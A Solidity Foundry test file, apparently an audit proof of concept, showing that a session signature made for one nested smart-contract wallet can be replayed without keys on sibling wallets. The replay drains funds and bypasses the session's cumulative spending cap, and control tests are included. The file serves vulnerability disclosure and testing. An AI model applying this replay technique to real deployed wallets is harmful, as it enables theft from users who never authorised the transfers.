// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.27;

/*
 * CHN-H1 (chain of GCV-H2 + ACL-H1): in a nested setup, an honest session payload signed for parent P1
 * can be replayed by a keyless third party on every sibling parent P2..Pn that has the same child wallet C
 * as sapient signer, and the session's cumulative limit never blocks it.
 *
 *  - GCV-H2: SessionSig.hashCallWithReplayProtection = keccak(chainId, space, nonce, callIdx, hashCall): no wallet.
 *    P's sapient leaf only commits to (C, weight, bytes32(1)); C's BaseAuth only appends msg.sender to parentWallets.
 *  - ACL-H1: SessionManager validates usage of msg.sender (= C), but incrementUsageLimit writes limitUsage[P],
 *    so the expected increment call data is identical for every parent and every later payload.
 */
import { Test } from "forge-std/Test.sol";

import { Factory } from "src/Factory.sol";
import { Stage1Module } from "src/Stage1Module.sol";
import { SessionManager } from "src/extensions/sessions/SessionManager.sol";
import {
  ParameterOperation, ParameterRule, Permission, UsageLimit
} from "src/extensions/sessions/explicit/Permission.sol";
import { Payload } from "src/modules/Payload.sol";

import { ScsiLib } from "./invariants/ScsiBase.sol";
import { SessLib } from "./invariants/SessionInvariants.t.sol";

interface IW_CHN1 {

  function execute(bytes calldata, bytes calldata) external payable;
  function readNonce(uint256) external view returns (uint256);

}

contract ChnH1Token {

  mapping(address => uint256) public balanceOf;

  function mint(address to, uint256 amt) external {
    balanceOf[to] += amt;
  }

  function transfer(address to, uint256 amt) external returns (bool) {
    require(balanceOf[msg.sender] >= amt, "balance");
    balanceOf[msg.sender] -= amt;
    balanceOf[to] += amt;
    return true;
  }

}

contract CHN_H1_Test is Test {

  Factory factory;
  Stage1Module module;
  SessionManager sm;
  ChnH1Token token;

  uint256 constant S_PK = 0x5E55; // dapp session key S (honest)
  address S;
  address M = address(0x3E3C); // merchant (the only permitted recipient)
  address attacker = address(0xBAD); // holds no keys
  address relayer = address(0xBEEF);

  uint256 constant SPACE = 1234;
  uint256 constant AMT = 100e6;
  uint256 constant CAP = 100e6; // cumulative cap on transferred amount

  Permission perm;
  bytes sessionCfg;
  bytes32 sessionRoot;
  bytes32 usageHash;

  address C; // child wallet holding the session configuration
  address P1;
  address[] siblings; // P2..P5, each controlled by C (plus its own, unused, owner key leaf)

  function setUp() public {
    factory = new Factory();
    module = new Stage1Module(address(factory), address(0));
    sm = new SessionManager();
    token = new ChnH1Token();
    S = vm.addr(S_PK);

    // S may call token.transfer(M, amount) with cumulative amount <= CAP
    Permission[] memory perms = new Permission[](1);
    perms[0].target = address(token);
    perms[0].rules = new ParameterRule[](3);
    perms[0].rules[0] = ParameterRule({
      cumulative: false,
      operation: ParameterOperation.EQUAL,
      value: bytes32(ChnH1Token.transfer.selector),
      offset: 0,
      mask: bytes32(bytes4(0xffffffff))
    });
    perms[0].rules[1] = ParameterRule({
      cumulative: false,
      operation: ParameterOperation.EQUAL,
      value: bytes32(uint256(uint160(M))),
      offset: 4,
      mask: bytes32(type(uint256).max)
    });
    perms[0].rules[2] = ParameterRule({
      cumulative: true,
      operation: ParameterOperation.LESS_THAN_OR_EQUAL,
      value: bytes32(CAP),
      offset: 36,
      mask: bytes32(type(uint256).max)
    });
    perm = perms[0];
    usageHash = keccak256(abi.encode(S, perms[0], uint256(2)));

    bytes memory permBody = SessLib.encodeSessionPerms(S, 0, 0, uint64(block.timestamp + 10 days), perms);
    address blacklisted = address(0xB1AC);
    address identity = address(0x1D1D);
    bytes32 l1 = keccak256(abi.encodePacked(uint8(0), permBody));
    bytes32 l2 = keccak256(abi.encodePacked(uint8(3), blacklisted));
    bytes32 l3 = keccak256(abi.encodePacked(uint8(4), identity));
    sessionRoot = keccak256(abi.encodePacked(keccak256(abi.encodePacked(l1, l2)), l3));
    sessionCfg = abi.encodePacked(uint8(0x00), permBody, uint8(0x31), blacklisted, uint8(0x40), identity);

    C = factory.deploy(address(module), ScsiLib.imageHash(_cLeaves(), 1, 0, address(0)));
    P1 = factory.deploy(address(module), ScsiLib.imageHash(_p1Leaves(), 1, 0, address(0)));
    for (uint256 i = 2; i <= 5; i++) {
      address p = factory.deploy(address(module), ScsiLib.imageHash(_sibLeaves(_owner(i)), 1, 0, address(0)));
      siblings.push(p);
      token.mint(p, 1000e6);
    }
    token.mint(P1, 1000e6);
    token.mint(C, 1000e6);
  }

  // ---------------------------------------------------------------- encoding

  function _owner(
    uint256 i
  ) internal pure returns (address) {
    return address(uint160(0xA000 + i));
  }

  function _cLeaves() internal view returns (ScsiLib.Leaf[] memory l) {
    l = new ScsiLib.Leaf[](1);
    l[0] = ScsiLib.Leaf(ScsiLib.LEAF_SAPIENT, address(sm), 1, sessionRoot);
  }

  function _p1Leaves() internal view returns (ScsiLib.Leaf[] memory l) {
    l = new ScsiLib.Leaf[](1);
    l[0] = ScsiLib.Leaf(ScsiLib.LEAF_SAPIENT, C, 1, bytes32(uint256(1))); // C's recoverSapientSignature returns 1
  }

  /// siblings have a different tree than P1 (extra owner key leaf) so the attacker really re-wraps
  function _sibLeaves(
    address owner
  ) internal view returns (ScsiLib.Leaf[] memory l) {
    l = new ScsiLib.Leaf[](2);
    l[0] = ScsiLib.Leaf(ScsiLib.LEAF_ECDSA, owner, 1, bytes32(0));
    l[1] = ScsiLib.Leaf(ScsiLib.LEAF_SAPIENT, C, 1, bytes32(uint256(1)));
  }

  function _cSig(
    bytes memory sessionSig
  ) internal view returns (bytes memory) {
    bytes[] memory parts = new bytes[](1);
    parts[0] = sessionSig;
    return ScsiLib.encodeSig(_cLeaves(), parts, 1, 0);
  }

  function _p1Sig(
    bytes memory sessionSig
  ) internal view returns (bytes memory) {
    bytes[] memory parts = new bytes[](1);
    parts[0] = _cSig(sessionSig);
    return ScsiLib.encodeSig(_p1Leaves(), parts, 1, 0);
  }

  /// attacker-built: public trees only, no key material
  function _sibSig(address owner, bytes memory sessionSig) internal view returns (bytes memory) {
    bytes[] memory parts = new bytes[](2);
    parts[1] = _cSig(sessionSig);
    return ScsiLib.encodeSig(_sibLeaves(owner), parts, 1, 0);
  }

  /// S signs each call of (space, nonce, calls). Nothing wallet-specific is signed.
  function _sessionSig(
    Payload.Decoded memory d
  ) internal view returns (bytes memory out) {
    out = abi.encodePacked(uint24(sessionCfg.length), sessionCfg, uint8(0));
    for (uint256 i = 0; i < d.calls.length; i++) {
      out = abi.encodePacked(out, uint8(0), ScsiLib.signCompact(S_PK, SessLib.callHash(d, i)));
    }
  }

  /// X = [incrementUsageLimit([{h, inc}]) REVERT_ON_ERROR, token.transfer(M, AMT)]
  function _calls(
    uint256 inc
  ) internal view returns (Payload.Call[] memory calls) {
    UsageLimit[] memory limits = new UsageLimit[](1);
    limits[0] = UsageLimit(usageHash, inc);
    calls = new Payload.Call[](2);
    calls[0] = ScsiLib.call_(address(sm), 0, abi.encodeCall(sm.incrementUsageLimit, (limits)));
    calls[1] = ScsiLib.call_(address(token), 0, abi.encodeCall(ChnH1Token.transfer, (M, AMT)));
  }

  function _try(address wallet, bytes memory packed, bytes memory sig, address from) internal returns (bool ok) {
    vm.prank(from);
    try IW_CHN1(wallet).execute(packed, sig) {
      ok = true;
    } catch (bytes memory err) {
      emit log_named_bytes("revert data", err);
    }
  }

  // ---------------------------------------------------------------- attack

  function test_CHN_H1_keylessReplayOnSiblingParents() public {
    // 1. S honestly signs X for P1 at (SPACE, 0); a relayer executes it on P1.
    Payload.Call[] memory calls = _calls(AMT);
    Payload.Decoded memory d = ScsiLib.decoded(SPACE, 0, calls);
    bytes memory packed = ScsiLib.pack(SPACE, 0, calls);
    bytes memory sSig = _sessionSig(d); // the only thing S ever signed
    assertTrue(_try(P1, packed, _p1Sig(sSig), relayer), "honest execution on P1");
    assertEq(token.balanceOf(P1), 900e6);
    assertEq(token.balanceOf(M), AMT);
    assertEq(sm.getLimitUsage(C, usageHash), 0, "usage validated (C) stays 0");
    assertEq(sm.getLimitUsage(P1, usageHash), AMT, "usage written to P1");

    // 2. Attacker (no keys) copies S's session signature from P1's tx, re-wraps it in each sibling's
    //    public tree and executes the byte-identical payload on P2..P5.
    for (uint256 i = 0; i < siblings.length; i++) {
      address p = siblings[i];
      assertEq(IW_CHN1(p).readNonce(SPACE), 0);
      bool ok = _try(p, packed, _sibSig(_owner(i + 2), sSig), attacker);
      assertTrue(ok, "keyless replay on sibling succeeded");
      // IMPACT on this sibling
      assertEq(token.balanceOf(p), 900e6, "sibling lost AMT it never authorised");
      assertEq(IW_CHN1(p).readNonce(SPACE), 1, "sibling's nonce consumed (front-run/burned)");
      assertEq(sm.getLimitUsage(p, usageHash), AMT, "written usage of sibling (never read)");
      assertEq(sm.getLimitUsage(C, usageHash), 0, "validated usage still 0");
    }

    // IMPACT: merchant received 5x, i.e. 5x the session's cumulative cap, from one honest signature.
    assertEq(token.balanceOf(M), 5 * AMT, "M paid by P1 and by every sibling");
    assertGt(token.balanceOf(M), CAP, "cumulative cap of the session never blocked the replays");
  }

  // ---------------------------------------------------------------- controls

  /// Control A: the session signature IS bound to (space, nonce). Replaying on a sibling at a different
  /// space, or after the sibling already used nonce 0 in SPACE, fails and moves nothing.
  function test_control_replayAtOtherSpaceOrNonce_fails() public {
    Payload.Call[] memory calls = _calls(AMT);
    bytes memory sSig = _sessionSig(ScsiLib.decoded(SPACE, 0, calls));
    address p2 = siblings[0];

    // different space: P2 nonce there is also 0, only the signed hash differs
    assertFalse(_try(p2, ScsiLib.pack(SPACE + 1, 0, calls), _sibSig(_owner(2), sSig), attacker), "other space");
    // nonce 1 (signature was for nonce 0)
    assertFalse(_try(p2, ScsiLib.pack(SPACE, 1, calls), _sibSig(_owner(2), sSig), attacker), "other nonce");
    assertEq(token.balanceOf(p2), 1000e6, "P2 untouched");
    assertEq(token.balanceOf(M), 0);

    // Once P2 executed its own op at (SPACE, 0), the replay is a bad nonce
    assertTrue(_try(P1, ScsiLib.pack(SPACE, 0, calls), _p1Sig(sSig), relayer));
    assertTrue(_try(p2, ScsiLib.pack(SPACE, 0, calls), _sibSig(_owner(2), sSig), relayer));
    assertFalse(_try(p2, ScsiLib.pack(SPACE, 0, calls), _sibSig(_owner(2), sSig), attacker), "nonce used");
  }

  /// Control B: non-nested use of the same session (C executes directly). The cumulative cap is enforced:
  /// a second 100e6 transfer is rejected whether the increment says 200e6 (over cap) or stale 100e6.
  function test_control_directWallet_capEnforced() public {
    Payload.Call[] memory c0 = _calls(AMT);
    assertTrue(_try(C, ScsiLib.pack(SPACE, 0, c0), _cSig(_sessionSig(ScsiLib.decoded(SPACE, 0, c0))), relayer));
    assertEq(sm.getLimitUsage(C, usageHash), AMT);

    Payload.Call[] memory c1 = _calls(2 * AMT);
    assertFalse(
      _try(C, ScsiLib.pack(SPACE, 1, c1), _cSig(_sessionSig(ScsiLib.decoded(SPACE, 1, c1))), relayer), "over cap"
    );
    Payload.Call[] memory c2 = _calls(AMT);
    assertFalse(
      _try(C, ScsiLib.pack(SPACE, 1, c2), _cSig(_sessionSig(ScsiLib.decoded(SPACE, 1, c2))), relayer),
      "stale increment"
    );
    assertEq(token.balanceOf(C), 900e6);
    assertEq(token.balanceOf(M), AMT, "only one capped payment on a non-nested wallet");
  }

}
